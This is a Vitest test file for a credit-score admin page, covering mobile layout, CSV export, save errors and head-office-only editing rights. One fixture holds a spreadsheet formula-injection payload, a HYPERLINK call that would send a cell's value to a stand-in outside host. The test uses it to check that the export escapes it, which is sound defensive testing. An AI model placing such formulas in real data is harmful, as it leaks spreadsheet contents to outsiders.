// @vitest-environment happy-dom
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { cleanup, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const api = vi.hoisted(() => ({
  getCreditScoreConfig: vi.fn(),
  getCreditScores: vi.fn(),
  putCreditScoreConfig: vi.fn(),
}));

vi.mock("@/lib/api/adminModulesApi", () => api);
const toastSpy = vi.hoisted(() => ({ error: vi.fn(), success: vi.fn() }));
vi.mock("react-hot-toast", () => ({ default: toastSpy }));

const perms = vi.hoisted(() => ({
  /** The admin's scope: head office, a region lead, or a country team. */
  scope: "hq" as "hq" | "region" | "country",
  /** False while the session and the role list are still loading. */
  ready: true,
}));
vi.mock("@/hooks/usePermissions", async () => {
  // The app's own head-office rule (#5326), so the page reads what it reads.
  const { canChangeGlobalSetting } = await vi.importActual<
    typeof import("@/lib/rbac/geoScope")
  >("@/lib/rbac/geoScope");
  return {
    usePermissions: () => ({
      ready: perms.ready,
      canChangeGlobalSetting: canChangeGlobalSetting(perms.scope),
    }),
  };
});

/** #5367: why Edit is off for an admin outside head office. */
const HEAD_OFFICE_NOTE =
  "The scoring configuration is set by head office for every country, so it is read only here.";

// The real CSV builder runs; only the browser download is captured.
const csvDownload = vi.hoisted(() => ({ downloadCsv: vi.fn() }));
vi.mock("@/lib/csvExport", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/csvExport")>()),
  downloadCsv: csvDownload.downloadCsv,
}));

import CreditScoreManagement from "./CreditScoreManagement";

function renderTable() {
  const queryClient = new QueryClient({
    defaultOptions: { queries: { retry: false } },
  });
  return render(
    <QueryClientProvider client={queryClient}>
      <CreditScoreManagement />
    </QueryClientProvider>,
  );
}

function setViewport(widthPx: number) {
  Object.defineProperty(window, "innerWidth", {
    configurable: true,
    writable: true,
    value: widthPx,
  });
}

beforeEach(() => {
  perms.scope = "hq";
  perms.ready = true;
  api.putCreditScoreConfig.mockReset();
  api.getCreditScoreConfig.mockResolvedValue({
    transactionWeight: 40,
    referralWeight: 30,
    membershipWeight: 30,
    tiers: [{ name: "bronze", min: 0, max: 299 }],
  });
  api.getCreditScores.mockResolvedValue({
    data: [
      {
        userId: "u-1",
        userName: "Somchai",
        email: "somchai@example.com",
        currentScore: 120,
        tier: "bronze",
        lastUpdated: "2026-07-01T00:00:00.000Z",
        history: [],
        factors: [],
      },
    ],
    page: 1,
    totalPages: 1,
    total: 1,
    limit: 10,
  });
});

afterEach(() => {
  setViewport(1280);
  cleanup();
});

describe("CreditScoreManagement list layout", () => {
  it("given a phone-width container > then each score is a card, not a table row", async () => {
    setViewport(800);
    renderTable();
    expect(await screen.findByRole("article")).toBeInTheDocument();
    expect(screen.getByText("Somchai")).toBeInTheDocument();
    expect(screen.queryByRole("columnheader")).not.toBeInTheDocument();
  });

  it("given a desktop-width container > then the table is still shown", async () => {
    setViewport(1280);
    renderTable();
    await waitFor(() => {
      expect(
        screen.getByRole("columnheader", { name: "User" }),
      ).toBeInTheDocument();
    });
    expect(screen.queryByRole("article")).not.toBeInTheDocument();
  });
});

describe("CreditScoreManagement CSV export", () => {
  it("given a name a spreadsheet would run as a formula > then the export keeps the columns and opens it as text", async () => {
    setViewport(1280);
    api.getCreditScores.mockResolvedValue({
      data: [
        {
          userId: "u-1",
          userName: '=HYPERLINK("https://x.test/?"&C2,"open")',
          email: "somchai@example.com",
          currentScore: 120,
          tier: "bronze",
          lastUpdated: "2026-07-01T00:00:00.000Z",
          history: [],
          factors: [],
        },
      ],
      page: 1,
      totalPages: 1,
      total: 1,
      limit: 10,
    });
    renderTable();
    await screen.findByText("somchai@example.com");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    const [filename, csv] = csvDownload.downloadCsv.mock.calls[0] as [
      string,
      string,
    ];
    expect(filename).toBe("credit-scores.csv");
    expect(csv.split("\r\n")).toEqual([
      "userId,userName,email,score,tier,lastUpdated",
      'u-1,"\'=HYPERLINK(""https://x.test/?""&C2,""open"")",somchai@example.com,120,bronze,2026-07-01T00:00:00.000Z',
    ]);
  });
});

// #5326 review r1 L2: the scoring config is head office's, so the API
// refuses a region lead or a country admin with 403. Since #5367 the classic
// page (the credit-score piece off) offers Edit to head office only, and a
// save the server still refuses (a session whose scope changed since sign-in)
// says why nothing saved.
describe("CreditScoreManagement config save", () => {
  it("given the server refuses the save > then its words show as an error and the form stays open", async () => {
    setViewport(1280);
    toastSpy.error.mockClear();
    toastSpy.success.mockClear();
    api.putCreditScoreConfig.mockReset().mockRejectedValue({
      status: 403,
      data: {
        statusCode: 403,
        code: "GLOBAL_SETTING_COUNTRY_SCOPED",
        message:
          "This setting applies to every country, so only head office can change it. Nothing was saved.",
      },
    });
    const user = userEvent.setup();
    renderTable();
    const edit = await screen.findByRole("button", { name: "Edit" });
    await waitFor(() => expect(edit).toBeEnabled());
    await user.click(edit);
    await user.click(screen.getByRole("button", { name: "Save" }));

    await waitFor(() =>
      expect(toastSpy.error).toHaveBeenCalledWith(
        "Not saved. This setting applies to every country, so only head office can change it. Nothing was saved.",
      ),
    );
    expect(api.putCreditScoreConfig).toHaveBeenCalledTimes(1);
    expect(toastSpy.success).not.toHaveBeenCalled();
    expect(screen.getByRole("button", { name: "Save" })).toBeInTheDocument();
  });

  it("given the server saves it > then a success toast and the form closes", async () => {
    setViewport(1280);
    toastSpy.error.mockClear();
    toastSpy.success.mockClear();
    api.putCreditScoreConfig.mockReset().mockResolvedValue({
      success: true,
      config: {
        transactionWeight: 40,
        referralWeight: 30,
        membershipWeight: 30,
        tiers: [{ name: "bronze", min: 0, max: 299 }],
      },
    });
    const user = userEvent.setup();
    renderTable();
    const edit = await screen.findByRole("button", { name: "Edit" });
    await waitFor(() => expect(edit).toBeEnabled());
    await user.click(edit);
    await user.click(screen.getByRole("button", { name: "Save" }));

    await waitFor(() =>
      expect(toastSpy.success).toHaveBeenCalledWith("Config saved"),
    );
    expect(toastSpy.error).not.toHaveBeenCalled();
    expect(
      await screen.findByRole("button", { name: "Edit" }),
    ).toBeInTheDocument();
  });
});

// #5367 (founder decision, 3 Nov 2026): the set-up scores members in every
// country, so only head office changes it (#5326). A region lead or a country
// team reads it, with the reason by the greyed Edit, and can send nothing.
describe("CreditScoreManagement scoring configuration is head office's (#5367)", () => {
  it.each(["region", "country"] as const)(
    "given a %s admin > then Edit is greyed with the reason, and nothing can be sent",
    async (scope) => {
      perms.scope = scope;
      setViewport(1280);
      const user = userEvent.setup();
      renderTable();
      await screen.findByText("Transactions");

      const edit = screen.getByRole("button", { name: "Edit" });
      expect(edit).toBeDisabled();
      expect(edit).toHaveAccessibleDescription(HEAD_OFFICE_NOTE);
      expect(screen.getByText(HEAD_OFFICE_NOTE)).toBeInTheDocument();
      expect(screen.getByText("40%")).toBeInTheDocument();

      await user.click(edit);
      expect(screen.queryByRole("button", { name: "Save" })).toBeNull();
      expect(screen.queryByRole("spinbutton")).toBeNull();
      expect(api.putCreditScoreConfig).not.toHaveBeenCalled();
    },
  );

  it.each(["hq", "region"] as const)(
    "given a %s session whose access is still loading > then Edit stays greyed, with no reason yet",
    async (scope) => {
      perms.scope = scope;
      perms.ready = false;
      setViewport(1280);
      renderTable();
      await screen.findByText("Transactions");

      expect(screen.getByRole("button", { name: "Edit" })).toBeDisabled();
      expect(screen.queryByText(HEAD_OFFICE_NOTE)).toBeNull();
    },
  );

  it("given the form is open and the admin's access then reads as a region lead > then the form closes and nothing can be sent", async () => {
    setViewport(1280);
    const queryClient = new QueryClient({
      defaultOptions: { queries: { retry: false } },
    });
    const page = () => (
      <QueryClientProvider client={queryClient}>
        <CreditScoreManagement />
      </QueryClientProvider>
    );
    const user = userEvent.setup();
    const { rerender } = render(page());
    const edit = await screen.findByRole("button", { name: "Edit" });
    await waitFor(() => expect(edit).toBeEnabled());
    await user.click(edit);
    expect(screen.getByRole("button", { name: "Save" })).toBeInTheDocument();

    perms.scope = "region";
    rerender(page());

    expect(screen.queryByRole("button", { name: "Save" })).toBeNull();
    expect(screen.getByRole("button", { name: "Edit" })).toBeDisabled();
    expect(screen.getByText(HEAD_OFFICE_NOTE)).toBeInTheDocument();
    expect(api.putCreditScoreConfig).not.toHaveBeenCalled();
  });

  it("given head office > then Edit opens the form as before, with no note", async () => {
    setViewport(1280);
    const user = userEvent.setup();
    renderTable();
    const edit = await screen.findByRole("button", { name: "Edit" });
    await waitFor(() => expect(edit).toBeEnabled());
    expect(screen.queryByText(HEAD_OFFICE_NOTE)).toBeNull();

    await user.click(edit);
    expect(screen.getByRole("button", { name: "Save" })).toBeInTheDocument();
    expect(screen.getAllByRole("spinbutton").length).toBeGreaterThan(0);
  });
});
